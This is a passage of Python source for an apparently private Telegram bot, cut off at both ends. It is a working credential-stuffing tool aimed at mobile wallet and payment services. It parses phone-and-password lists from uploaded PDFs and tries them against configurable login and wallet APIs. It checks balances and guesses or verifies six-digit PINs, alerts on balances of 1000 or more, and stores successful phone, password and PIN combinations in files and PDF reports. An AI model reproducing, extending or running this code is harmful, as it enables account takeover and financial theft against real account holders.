            progress_dict = {k: 0 for k in apis_dict.keys()}
            save_baby_progress(creds, progress_dict)

        timeout = aiohttp.ClientTimeout(total=30, connect=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            tasks = []
            for k, v in apis_dict.items():
                try:
                    if resume and progress_dict.get(k, 0) >= len(creds):
                        continue
                    tasks.append(asyncio.create_task(
                        run_baby_worker(session, k, v, creds, progress_dict, update, context, user_id)))
                except Exception as e:
                    log(f"Baby task create err [{k}]: {e}")
            if tasks:
                await asyncio.gather(*tasks, return_exceptions=True)

        if user_data_store.get(user_id, {}).get("stop_flag"):
            await safe_send(context.bot.send_message, user_id, "🛑 *Baby Stopped & Saved.*", parse_mode="Markdown")
        else:
            try:
                if os.path.exists(BABY_PROGRESS_FILE):
                    os.remove(BABY_PROGRESS_FILE)
            except Exception:
                pass
            await safe_send(context.bot.send_message, user_id, "🎉 *Baby All APIs Completed!*", parse_mode="Markdown")
    except Exception as e:
        log(f"run_baby_all crash: {e}")
        traceback.print_exc()
        await safe_send(context.bot.send_message, user_id, f"❌ Baby crashed: {str(e)[:100]}")
    finally:
        user_tasks.pop(user_id, None)

async def run_dox_worker(session, api_key, api_info, creds, progress_dict, update, context, user_id, mode):
    api_name = api_info.get("name", api_key)
    info = progress_dict.get(api_key, {"last_index": 0, "hits": 0, "done": False})
    start_index = info.get("last_index", 0)
    total = len(creds)
    results, skipped = [], []
    log(f"🚀 [Dox - {api_name}] Started from {start_index}/{total}")

    msg = await safe_send(context.bot.send_message, user_id,
                          f"🚀 *{api_name}*... ({start_index}/{total})", parse_mode="Markdown")
    try:
        for i in range(start_index, total):
            if user_data_store.get(user_id, {}).get("stop_flag"):
                break
            try:
                cred = creds[i]
                cred_pin = cred.get("pin", "000000")

                if mode == "EP" and (cred_pin == "000000" or not cred_pin):
                    skipped.append(cred)
                    progress_dict[api_key] = {"last_index": i + 1, "hits": len(results), "done": False}
                    await asyncio.sleep(0.1)
                    continue

                pin_arg = cred_pin if mode == "EP" else "guess"
                res, err = await check_single_account(session, api_info, cred["phone"], cred["password"],
                                                       mode="TP", pin_arg=pin_arg)

                if res and res.get("type") == "pin":
                    results.append({"phone": cred["phone"], "password": cred["password"],
                                    "balance": res.get("balance", "0.00"), "pin": res.get("pin", "")})
                    save_hit(user_id, api_key, api_name, cred["phone"], cred["password"],
                             res.get("balance", "0.00"), pin=res.get("pin", "N/A"))
                    try:
                        if float(res.get("balance", "0")) >= 1000:
                            await safe_send(context.bot.send_message, user_id,
                                            f"🚨 *HIGH BALANCE!*\n📱 `{cred['phone']}`\n💰 *{res['balance']}*",
                                            parse_mode="Markdown")
                    except Exception:
                        pass

                    pin_val = res.get("pin", "")
                    if pin_val and re.fullmatch(r'\d{6}', pin_val):
                        if append_dox_hit(cred["phone"], cred["password"], pin_val, api_name):
                            try:
                                generate_dox_final_pdf(load_dox_hits())
                            except Exception:
                                pass

                progress_dict[api_key] = {"last_index": i + 1, "hits": len(results), "done": False}
                if (i + 1) % 10 == 0 or (i + 1) == total:
                    try:
                        all_a = get_all_apis()
                        snap = {k: all_a[k] for k in progress_dict.keys() if k in all_a}
                        save_dox_progress(user_id, creds, snap, mode, progress_dict)
                    except Exception:
                        pass
                if (i + 1) % 50 == 0 or (i + 1) == total:
                    if msg:
                        await safe_send(msg.edit_text,
                                        f"⏳ *{api_name}* Progress: {i + 1}/{total}\n✅ Hits: {len(results)}",
                                        parse_mode="Markdown")
                await asyncio.sleep(ACCOUNT_DELAY)
            except Exception as e:
                log(f"Dox worker item err [{api_name}]: {e}")
                continue

        progress_dict[api_key] = {"last_index": total, "hits": len(results), "done": True}

        if results:
            pdf_bytes, filename = generate_dox_result_pdf(results, api_name)
            if pdf_bytes and filename:
                await safe_send(context.bot.send_document, chat_id=user_id,
                                document=io.BytesIO(pdf_bytes), filename=filename,
                                caption=f"📁 *{api_name}* Done! ✅ Hits: {len(results)}",
                                parse_mode="Markdown")
        if skipped:
            sk_pdf_bytes, sk_filename = generate_dox_skipped_pdf(skipped, api_name)
            if sk_pdf_bytes and sk_filename:
                await safe_send(context.bot.send_document, chat_id=user_id,
                                document=io.BytesIO(sk_pdf_bytes), filename=sk_filename,
                                caption=f"⏭️ *{api_name}* Skipped: {len(skipped)}",
                                parse_mode="Markdown")
    except Exception as e:
        log(f"run_dox_worker crash [{api_name}]: {e}")
        traceback.print_exc()

async def run_dox_all(update, context, user_id, creds, apis_dict, mode, resume=False):
    try:
        if resume:
            prog = load_dox_progress()
            if not prog:
                try:
                    await update.message.reply_text("❌ No saved progress.")
                except Exception:
                    pass
                return
            creds = prog.get("credentials", [])
            mode = prog.get("mode", "EP")
            all_apis = get_all_apis()
            apis_dict = {k: all_apis[k] for k in prog.get("apis", {}).keys() if k in all_apis}
            progress_dict = prog.get("apis", {})
            if not apis_dict or not creds:
                try:
                    await update.message.reply_text("❌ Saved progress invalid.")
                except Exception:
                    pass
                return
        else:
            progress_dict = {k: {"last_index": 0, "hits": 0, "done": False} for k in apis_dict.keys()}
            save_dox_progress(user_id, creds, apis_dict, mode, progress_dict)

        timeout = aiohttp.ClientTimeout(total=30, connect=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            tasks = []
            for k, v in apis_dict.items():
                try:
                    if resume and progress_dict.get(k, {}).get("done"):
                        continue
                    tasks.append(asyncio.create_task(
                        run_dox_worker(session, k, v, creds, progress_dict, update, context, user_id, mode)))
                except Exception as e:
                    log(f"Dox task create err [{k}]: {e}")
            if tasks:
                await asyncio.gather(*tasks, return_exceptions=True)

        if user_data_store.get(user_id, {}).get("stop_flag"):
            await safe_send(context.bot.send_message, user_id, "🛑 *Dox Stopped & Saved.*", parse_mode="Markdown")
        else:
            try:
                if os.path.exists(DOX_PROGRESS_FILE):
                    os.remove(DOX_PROGRESS_FILE)
            except Exception:
                pass
            await safe_send(context.bot.send_message, user_id, "🎉 *Dox All APIs Completed!*", parse_mode="Markdown")
    except Exception as e:
        log(f"run_dox_all crash: {e}")
        traceback.print_exc()
        await safe_send(context.bot.send_message, user_id, f"❌ Dox crashed: {str(e)[:100]}")
    finally:
        user_tasks.pop(user_id, None)

# ==================== API CONTROL CENTER ====================
@owner_only
async def api_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add API", callback_data="api_add"),
             InlineKeyboardButton("📝 Edit API", callback_data="api_edit_list")],
            [InlineKeyboardButton("🗑️ Remove API", callback_data="api_remove_list")]
        ])
        text = "⚙️ *API Control Center*\n\nManage your APIs below:"
        if update.callback_query:
            try:
                await update.callback_query.edit_message_text(text, reply_markup=kb, parse_mode="Markdown")
            except Exception:
                pass
        else:
            await update.message.reply_text(text, reply_markup=kb, parse_mode="Markdown")
    except Exception as e:
        log(f"api_cmd err: {e}")
    return API_MENU

@owner_only
async def api_menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    data = query.data or ""

    try:
        if data == "api_add":
            await query.edit_message_text(
                "Send format:\n`Name|Login_URL|Wallet_URL|Origin|Referer`\n\nExample:\n"
                "`MyAPI|https://api.my.com/login|https://api.my.com/wallet|https://app.my.com|https://app.my.com/`",
                parse_mode="Markdown")
            return API_ADD

        elif data == "api_edit_list":
            apis = get_all_apis()
            kb, row = [], []
            for k, v in apis.items():
                row.append(InlineKeyboardButton(v.get("name", k), callback_data=f"api_edit_{k}"))
                if len(row) == 2:
                    kb.append(row)
                    row = []
            if row:
                kb.append(row)
            kb.append([InlineKeyboardButton("🔙 Back", callback_data="api_back")])
            await query.edit_message_text("Select API to Edit:", reply_markup=InlineKeyboardMarkup(kb))
            return API_EDIT_SELECT

        elif data == "api_remove_list":
            apis = get_all_apis()
            kb, row = [], []
            for k, v in apis.items():
                row.append(InlineKeyboardButton(f"❌ {v.get('name', k)}", callback_data=f"api_del_{k}"))
                if len(row) == 2:
                    kb.append(row)
                    row = []
            if row:
                kb.append(row)
            kb.append([InlineKeyboardButton("🔙 Back", callback_data="api_back")])
            await query.edit_message_text("Select API to Remove:", reply_markup=InlineKeyboardMarkup(kb))
            return API_REMOVE_SELECT

        elif data == "api_back":
            return await api_cmd(update, context)
    except Exception as e:
        log(f"api_menu_callback err: {e}")
    return API_MENU

@owner_only
async def api_add_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        parts = (update.message.text or "").strip().split("|")
        if len(parts) < 5:
            await update.message.reply_text("❌ Invalid format. Try again or /cancel.")
            return API_ADD
        name, login, wallet, origin, referer = [p.strip() for p in parts[:5]]
        key = name.lower().replace(" ", "_")
        custom = load_custom_apis()
        custom[key] = {"name": name, "login_url": login, "wallet_url": wallet,
                       "origin": origin, "referer": referer}
        save_custom_apis(custom)
        await update.message.reply_text(f"✅ API *{name}* Added!", parse_mode="Markdown")
        return await start_router(update, context)
    except Exception as e:
        log(f"api_add_input err: {e}")
        try:
            await update.message.reply_text("❌ Error adding API.")
        except Exception:
            pass
        return API_ADD

@owner_only
async def api_edit_select(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    data = query.data or ""
    try:
        if data == "api_back":
            return await api_cmd(update, context)
        if data.startswith("api_edit_"):
            key = data[len("api_edit_"):]
            apis = get_all_apis()
            api = apis.get(key)
            if not api:
                await query.edit_message_text("❌ Not found.")
                return API_EDIT_SELECT
            user_data_store[query.from_user.id] = {"edit_api_key": key}
            await query.edit_message_text(
                f"Editing *{api.get('name', '')}*.\nSend new format:\n`Name|Login|Wallet|Origin|Referer`\n\n"
                f"Current:\n`{api.get('name', '')}|{api.get('login_url', '')}|{api.get('wallet_url', '')}|{api.get('origin', '')}|{api.get('referer', '')}`",
                parse_mode="Markdown")
            return API_EDIT_DATA
    except Exception as e:
        log(f"api_edit_select err: {e}")
    return API_EDIT_SELECT

@owner_only
async def api_edit_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        parts = (update.message.text or "").strip().split("|")
        if len(parts) < 5:
            await update.message.reply_text("❌ Invalid format. Try again or /cancel.")
            return API_EDIT_DATA
        user_id = update.effective_user.id
        old_key = user_data_store.get(user_id, {}).get("edit_api_key")
        name, login, wallet, origin, referer = [p.strip() for p in parts[:5]]
        new_key = name.lower().replace(" ", "_")
        custom = load_custom_apis()
        if old_key in custom:
            del custom[old_key]
        if old_key in DEFAULT_APIS and new_key != old_key:
            custom[old_key] = {"deleted": True}
        custom[new_key] = {"name": name, "login_url": login, "wallet_url": wallet,
                          "origin": origin, "referer": referer}
        save_custom_apis(custom)
        await update.message.reply_text(f"✅ API *{name}* Updated!", parse_mode="Markdown")
        return await start_router(update, context)
    except Exception as e:
        log(f"api_edit_input err: {e}")
        try:
            await update.message.reply_text("❌ Error updating API.")
        except Exception:
            pass
        return API_EDIT_DATA

@owner_only
async def api_remove_select(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    data = query.data or ""
    try:
        if data == "api_back":
            return await api_cmd(update, context)
        if data.startswith("api_del_"):
            key = data[len("api_del_"):]
            custom = load_custom_apis()
            if key in DEFAULT_APIS:
                custom[key] = {"deleted": True}
            elif key in custom:
                del custom[key]
            save_custom_apis(custom)
            await query.edit_message_text("🗑️ API removed successfully!")
            return await start_router(update, context)
    except Exception as e:
        log(f"api_remove_select err: {e}")
    return API_REMOVE_SELECT

# ==================== ROUTER & MAIN HANDLERS ====================
@owner_only
async def start_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id if update.effective_user else update.callback_query.from_user.id
        if user_id in user_tasks and not user_tasks[user_id].done():
            try:
                user_tasks[user_id].cancel()
            except Exception:
                pass
    except Exception:
        pass

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("💰 Baby (Balance Check)", callback_data="route_baby")],
        [InlineKeyboardButton("🔍 Dox (PIN Verify)", callback_data="route_dox")]
    ])
    text = "🤖 *Select Bot Mode:*"
    try:
        if update.callback_query:
            await update.callback_query.edit_message_text(text, reply_markup=kb, parse_mode="Markdown")
        else:
            await update.message.reply_text(text, reply_markup=kb, parse_mode="Markdown")
    except Exception as e:
        log(f"start_router edit err: {e}")
    return ROUTER

# ── BABY HANDLERS ──
def _baby_kb(selected, apis):
    keyboard, row = [], []
    for k, v in apis.items():
        icon = "✅" if k in selected else "❌"
        row.append(InlineKeyboardButton(f"{icon} {v.get('name', k)}", callback_data=f"baby_toggle_{k}"))
        if len(row) == 2:
            keyboard.append(row)
            row = []
    if row:
        keyboard.append(row)
    keyboard.append([InlineKeyboardButton("🚀 ALL APIs", callback_data="baby_select_all")])
    keyboard.append([InlineKeyboardButton("Confirm & Upload PDF", callback_data="baby_confirm")])
    return InlineKeyboardMarkup(keyboard)

@owner_only
async def baby_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    try:
        user_id = query.from_user.id
        user_data_store[user_id] = {"stop_flag": True, "selected_apis": []}
        apis = get_all_apis()
        await query.edit_message_text("💰 *Baby Mode - Select APIs:*",
                                      reply_markup=_baby_kb([], apis), parse_mode="Markdown")
    except Exception as e:
        log(f"baby_start err: {e}")
    return BABY_API_SELECT

@owner_only
async def baby_toggle(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    try:
        user_id = query.from_user.id
        api_key = (query.data or "").replace("baby_toggle_", "")
        if user_id not in user_data_store:
            user_data_store[user_id] = {"selected_apis": []}
        selected = user_data_store[user_id].get("selected_apis", [])
        if api_key in selected:
            selected.remove(api_key)
        else:
            selected.append(api_key)
        user_data_store[user_id]["selected_apis"] = selected
        apis = get_all_apis()
        await query.edit_message_text("💰 *Baby Mode - Select APIs:*",
                                      reply_markup=_baby_kb(selected, apis), parse_mode="Markdown")
    except Exception as e:
        log(f"baby_toggle err: {e}")
    return BABY_API_SELECT

@owner_only
async def baby_select_all(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    try:
        user_id = query.from_user.id
        apis = get_all_apis()
        if user_id not in user_data_store:
            user_data_store[user_id] = {"selected_apis": []}
        selected = user_data_store[user_id].get("selected_apis", [])
        if len(selected) == len(apis):
            user_data_store[user_id]["selected_apis"] = []
        else:
            user_data_store[user_id]["selected_apis"] = list(apis.keys())
        selected = user_data_store[user_id]["selected_apis"]
        await query.edit_message_text("💰 *Baby Mode - Select APIs:*",
                                      reply_markup=_baby_kb(selected, apis), parse_mode="Markdown")
    except Exception as e:
        log(f"baby_select_all err: {e}")
    return BABY_API_SELECT

@owner_only
async def baby_confirm(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    user_id = query.from_user.id
    if not user_data_store.get(user_id, {}).get("selected_apis"):
        try:
            await query.answer("⚠️ Select at least 1 API!", show_alert=True)
        except Exception:
            pass
        return BABY_API_SELECT
    try:
        await query.edit_message_text("✅ *APIs Selected.*\n\n📄 Upload PDF:", parse_mode="Markdown")
    except Exception as e:
        log(f"baby_confirm err: {e}")
    return BABY_PDF

@owner_only
async def baby_pdf(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        if not update.message or not update.message.document:
            await update.message.reply_text("❌ No PDF received.")
            return ConversationHandler.END
        try:
            file = await update.message.document.get_file()
            pdf_data = await file.download_as_bytearray()
        except Exception as e:
            await update.message.reply_text(f"❌ Download failed: {str(e)[:80]}")
            return ConversationHandler.END

        creds = baby_extract_pdf(pdf_data)
        if not creds:
            await update.message.reply_text("❌ Invalid PDF or no accounts found.")
            return ConversationHandler.END

        all_apis = get_all_apis()
        selected = [k for k in user_data_store.get(user_id, {}).get("selected_apis", []) if k in all_apis]
        if not selected:
            await update.message.reply_text("❌ No valid APIs selected. /start again.")
            return ConversationHandler.END

        apis = {k: all_apis[k] for k in selected}
        await update.message.reply_text(f"📄 Parsed `{len(creds)}` Accounts. Starting Baby Mode...")
        user_data_store[user_id]["stop_flag"] = False
        user_tasks[user_id] = asyncio.create_task(run_baby_all(update, context, user_id, creds, apis))
    except Exception as e:
        log(f"baby_pdf err: {e}")
        traceback.print_exc()
        try:
            await update.message.reply_text(f"❌ Error: {str(e)[:100]}")
        except Exception:
            pass
    return ConversationHandler.END

# ── DOX HANDLERS ──
def _dox_kb(selected, apis):
    keyboard, row = [], []
    for k, v in apis.items():
        icon = "✅" if k in selected else "❌"
        row.append(InlineKeyboardButton(f"{icon} {v.get('name', k)}", callback_data=f"dox_toggle_{k}"))
        if len(row) == 2:
            keyboard.append(row)
            row = []
    if row:
        keyboard.append(row)
    keyboard.append([InlineKeyboardButton("🚀 ALL APIs", callback_data="dox_select_all")])
    keyboard.append([InlineKeyboardButton("Confirm & Upload PDF", callback_data="dox_confirm")])
    return InlineKeyboardMarkup(keyboard)

@owner_only
async def dox_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔍 EP (Exact PIN)", callback_data="dox_mode_EP")],
        [InlineKeyboardButton("🔮 GP (Guess PIN)", callback_data="dox_mode_GP")]
    ])
    try:
        await query.edit_message_text("🔍 *Dox Mode - Select PIN Verify Mode:*",
                                      reply_markup=kb, parse_mode="Markdown")
    except Exception as e:
        log(f"dox_start err: {e}")
    return DOX_MODE

@owner_only
async def dox_mode_select(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    try:
        user_id = query.from_user.id
        try:
            mode = (query.data or "").split("_")[2]
        except Exception:
            mode = "EP"
        user_data_store[user_id] = {"mode": mode, "stop_flag": False, "selected_apis": []}
        apis = get_all_apis()
        await query.edit_message_text(f"✅ Mode: *{mode}*\n\n🎯 *Select APIs:*",
                                      reply_markup=_dox_kb([], apis), parse_mode="Markdown")
    except Exception as e:
        log(f"dox_mode_select err: {e}")
    return DOX_API_SELECT

@owner_only
async def dox_toggle(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    try:
        user_id = query.from_user.id
        api_key = (query.data or "").replace("dox_toggle_", "")
        if user_id not in user_data_store:
            user_data_store[user_id] = {"selected_apis": [], "mode": "EP"}
        selected = user_data_store[user_id].get("selected_apis", [])
        if api_key in selected:
            selected.remove(api_key)
        else:
            selected.append(api_key)
        user_data_store[user_id]["selected_apis"] = selected
        apis = get_all_apis()
        mode = user_data_store[user_id].get("mode", "EP")
        await query.edit_message_text(f"✅ Mode: *{mode}*\n\n🎯 *Select APIs:*",
                                      reply_markup=_dox_kb(selected, apis), parse_mode="Markdown")
    except Exception as e:
        log(f"dox_toggle err: {e}")
    return DOX_API_SELECT

@owner_only
async def dox_select_all(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    try:
        user_id = query.from_user.id
        apis = get_all_apis()
        if user_id not in user_data_store:
            user_data_store[user_id] = {"selected_apis": [], "mode": "EP"}
        selected = user_data_store[user_id].get("selected_apis", [])
        if len(selected) == len(apis):
            user_data_store[user_id]["selected_apis"] = []
        else:
            user_data_store[user_id]["selected_apis"] = list(apis.keys())
        selected = user_data_store[user_id]["selected_apis"]
        mode = user_data_store[user_id].get("mode", "EP")
        await query.edit_message_text(f"✅ Mode: *{mode}*\n\n🎯 *Select APIs:*",
                                      reply_markup=_dox_kb(selected, apis), parse_mode="Markdown")
    except Exception as e:
        log(f"dox_select_all err: {e}")
    return DOX_API_SELECT

@owner_only
async def dox_confirm(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    user_id = query.from_user.id
    if not user_data_store.get(user_id, {}).get("selected_apis"):
        try:
            await query.answer("⚠️ Select at least 1 API!", show_alert=True)
        except Exception:
            pass
        return DOX_API_SELECT
    try:
        await query.edit_message_text("✅ *APIs Selected.*\n\n📄 Upload PDF:", parse_mode="Markdown")
    except Exception as e:
        log(f"dox_confirm err: {e}")
    return DOX_PDF

@owner_only
async def dox_pdf(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        if not update.message or not update.message.document:
            await update.message.reply_text("❌ No PDF received.")
            return ConversationHandler.END
        try:
            file = await update.message.document.get_file()
            pdf_data = await file.download_as_bytearray()
        except Exception as e:
            await update.message.reply_text(f"❌ Download failed: {str(e)[:80]}")
            return ConversationHandler.END

        creds = dox_extract_pdf(pdf_data)
        if not creds:
            await update.message.reply_text("❌ Invalid PDF or no accounts found.")
            return ConversationHandler.END

        all_apis = get_all_apis()
        selected = [k for k in user_data_store.get(user_id, {}).get("selected_apis", []) if k in all_apis]
        if not selected:
            await update.message.reply_text("❌ No valid APIs selected. /start again.")
            return ConversationHandler.END

        apis = {k: all_apis[k] for k in selected}
        mode = user_data_store[user_id].get("mode", "EP")
        await update.message.reply_text(f"📄 Parsed `{len(creds)}` Accounts. Starting Dox Mode ({mode})...")
        user_data_store[user_id]["stop_flag"] = False
        user_tasks[user_id] = asyncio.create_task(run_dox_all(update, context, user_id, creds, apis, mode))
    except Exception as e:
        log(f"dox_pdf err: {e}")
        traceback.print_exc()
        try:
            await update.message.reply_text(f"❌ Error: {str(e)[:100]}")
        except Exception:
            pass
    return ConversationHandler.END

# ── GLOBAL COMMANDS ──
@owner_only
async def help_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        text = (
            "📖 *Bot Commands Help*\n\n"
            "▶️ `/start` - Main Menu\n"
            "🔢 `/Number` - Single Number Check\n"
            "⚙️ `/api` - Manage APIs\n"
            "🛑 `/stop` - Stop Current Process\n"
            "▶️ `/resume` - Resume Stopped Process\n"
            "📊 `/check` - Check Progress\n"
            "📌 `/Pins` - Saved PINs List\n"
            "❓ `/help` - Show this menu"
        )
        await update.message.reply_text(text, parse_mode="Markdown")
    except Exception as e:
        log(f"help_cmd err: {e}")

@owner_only
async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        if user_id in user_tasks and not user_tasks[user_id].done():
            user_data_store.setdefault(user_id, {})["stop_flag"] = True
            await update.message.reply_text("🛑 *Stopping...* Progress will be saved.", parse_mode="Markdown")
        else:
            await update.message.reply_text("⚠️ No active process.")
    except Exception as e:
        log(f"stop_cmd err: {e}")

@owner_only
async def check_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if os.path.exists(BABY_PROGRESS_FILE):
            prog = load_baby_progress()
            if prog:
                text = "💰 *Baby Progress*\n\n"
                for k, idx in prog.get("progress", {}).items():
                    name = get_all_apis().get(k, {}).get('name', k)
                    text += f"• {name}: {idx}/{len(prog.get('creds', []))}\n"
                return await update.message.reply_text(text, parse_mode="Markdown")
        if os.path.exists(DOX_PROGRESS_FILE):
            prog = load_dox_progress()
            if prog:
                total = len(prog.get("credentials", []))
                text = f"🔍 *Dox Progress ({prog.get('mode', 'EP')})*\n\n"
                for k, info in prog.get("apis", {}).items():
                    name = get_all_apis().get(k, {}).get('name', k)
                    text += f"• {name}: {info.get('last_index', 0)}/{total} (Hits: {info.get('hits', 0)})\n"
                return await update.message.reply_text(text, parse_mode="Markdown")
        await update.message.reply_text("❌ No saved progress found.")
    except Exception as e:
        log(f"check_cmd err: {e}")
        try:
            await update.message.reply_text("❌ Error reading progress.")
        except Exception:
            pass

@owner_only
async def resume_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        if os.path.exists(BABY_PROGRESS_FILE):
            await update.message.reply_text("▶️ *Resuming Baby...*")
            user_data_store[user_id] = {"stop_flag": False}
            user_tasks[user_id] = asyncio.create_task(run_baby_all(update, context, user_id, None, None, resume=True))
        elif os.path.exists(DOX_PROGRESS_FILE):
            await update.message.reply_text("▶️ *Resuming Dox...*")
            user_data_store[user_id] = {"stop_flag": False}
            user_tasks[user_id] = asyncio.create_task(run_dox_all(update, context, user_id, None, None, None, resume=True))
        else:
            await update.message.reply_text("❌ No saved progress.")
    except Exception as e:
        log(f"resume_cmd err: {e}")
        try:
            await update.message.reply_text(f"❌ Resume error: {str(e)[:80]}")
        except Exception:
            pass

@owner_only
async def pins_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        hits = load_dox_hits()
        if not hits:
            return await update.message.reply_text("❌ No PINs saved yet.")
        text = f"📌 *Saved PINs ({len(hits)})*\n\n"
        for k, v in hits.items():
            apis_str = ', '.join(v.get('apis', [])) if isinstance(v.get('apis'), set) else str(v.get('apis'))
            text += f"📱 `{v.get('phone', '')}` | 🔑 `{v.get('password', '')}` | 🔢 `{v.get('pin', '')}` | 📡 {apis_str}\n"
        if len(text) > 4000:
            await update.message.reply_document(
                document=io.BytesIO(text.encode()), filename="saved_pins.txt")
        else:
            await update.message.reply_text(text, parse_mode="Markdown")
    except Exception as e:
        log(f"pins_cmd err: {e}")
        try:
            await update.message.reply_text("❌ Error reading PINs.")
        except Exception:
            pass

# ── /NUMBER COMMAND ──
@owner_only
async def number_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        user_data_store.setdefault(user_id, {})["stop_flag"] = True
        apis = get_all_apis()
        if not apis:
            await update.message.reply_text("❌ No APIs available.")
            return WAIT_NUM_API
        kb = [[InlineKeyboardButton("🌐 ALL APIs", callback_data="numapi_ALL")]]
        row = []
        for k, v in apis.items():
            row.append(InlineKeyboardButton(v.get("name", k), callback_data=f"numapi_{k}"))
            if len(row) == 2:
                kb.append(row)
                row = []
        if row:
            kb.append(row)
        await update.message.reply_text("🛑 Process Stopped.\n\nSelect API for Single Check:",
                                        reply_markup=InlineKeyboardMarkup(kb))
    except Exception as e:
        log(f"number_cmd err: {e}")
        try:
            await update.message.reply_text("❌ Error.")
        except Exception:
            pass
    return WAIT_NUM_API

@owner_only
async def handle_num_api(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    try:
        data = query.data or ""
        api_key = data[len("numapi_"):] if data.startswith("numapi_") else ""
        user_data_store.setdefault(query.from_user.id, {})["num_api"] = api_key
        await query.edit_message_text(
            "✅ API Selected.\n\nSend: `phone password [pin/guess]`\n\n"
            "• `phone password` -> Only Balance\n"
            "• `phone password guess` -> PIN + Balance\n"
            "• `phone password 123456` -> Exact PIN + Balance",
            parse_mode="Markdown")
    except Exception as e:
        log(f"handle_num_api err: {e}")
    return WAIT_NUM_INPUT

@owner_only
async def handle_num_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        args = (update.message.text or "").strip().split()
        if len(args) < 2:
            await update.message.reply_text("❌ Invalid format. Send: phone password [pin/guess]")
            return WAIT_NUM_INPUT

        phone, password = args[0], args[1]
        cleaned_phone = clean_phone(phone)
        if not cleaned_phone:
            await update.message.reply_text("❌ Invalid phone number.")
            return WAIT_NUM_INPUT
        phone = cleaned_phone

        mode, pin_arg = "TC", None
        if len(args) > 2:
            mode = "TP"
            pin_arg = args[2].lower() if args[2].lower() == "guess" else args[2]

        api_key = user_data_store.get(user_id, {}).get("num_api")
        all_apis = get_all_apis()
        if not api_key:
            await update.message.reply_text("❌ No API selected. /Number again.")
            return ConversationHandler.END
        if api_key != "ALL" and api_key not in all_apis:
            await update.message.reply_text("❌ Selected API no longer exists. /Number again.")
            return ConversationHandler.END

        apis = all_apis if api_key == "ALL" else {api_key: all_apis[api_key]}
        msg = await safe_send(update.message.reply_text, f"⏳ Testing on {len(apis)} APIs...")
        results = []

        timeout = aiohttp.ClientTimeout(total=30)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            for k, v in apis.items():
                try:
                    res, err = await check_single_account(session, v, phone, password, mode, pin_arg)
                    if res:
                        if res.get("type") == "balance":
                            results.append(f"✅ {v.get('name', k)}: Bal = `{res.get('balance', '0.00')}`")
                        elif res.get("type") == "pin":
                            pin_status = res.get('pin') if res.get('pin') else "No PIN matched"
                            results.append(f"✅ {v.get('name', k)}: PIN = `{pin_status}` | Bal = `{res.get('balance', '0.00')}`")
                    else:
                        results.append(f"❌ {v.get('name', k)}: {err}")
                except Exception as e:
                    log(f"handle_num_input item err: {e}")
                    results.append(f"❌ {v.get('name', k)}: Error")
                try:
                    await asyncio.sleep(1.5)
                except Exception:
                    pass

        final_text = f"📱 *{phone}* Results:\n\n" + "\n".join(results)
        if msg:
            await safe_send(msg.edit_text, final_text, parse_mode="Markdown")
        else:
            await safe_send(context.bot.send_message, user_id, final_text, parse_mode="Markdown")
    except Exception as e:
        log(f"handle_num_input err: {e}")
        traceback.print_exc()
        try:
            await update.message.reply_text(f"❌ Error: {str(e)[:100]}")
        except Exception:
            pass
    return ConversationHandler.END

# ==================== ERROR HANDLER ====================
async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    try:
        log(f"Update {update} caused error {context.error}")
        traceback.print_exc()
    except Exception:
        pass

# ==================== MAIN ====================
def main():
    try:
        init_database()
    except Exception as e:
        log(f"init_database fail in main: {e}")

    app = Application.builder().token(BOT_TOKEN).build()

    conv = ConversationHandler(
        entry_points=[CommandHandler("start", start_router)],
        states={
            ROUTER: [
                CallbackQueryHandler(baby_start, pattern="^route_baby$"),
                CallbackQueryHandler(dox_start, pattern="^route_dox$"),
            ],
            BABY_API_SELECT: [
                CallbackQueryHandler(baby_toggle, pattern="^baby_toggle_"),
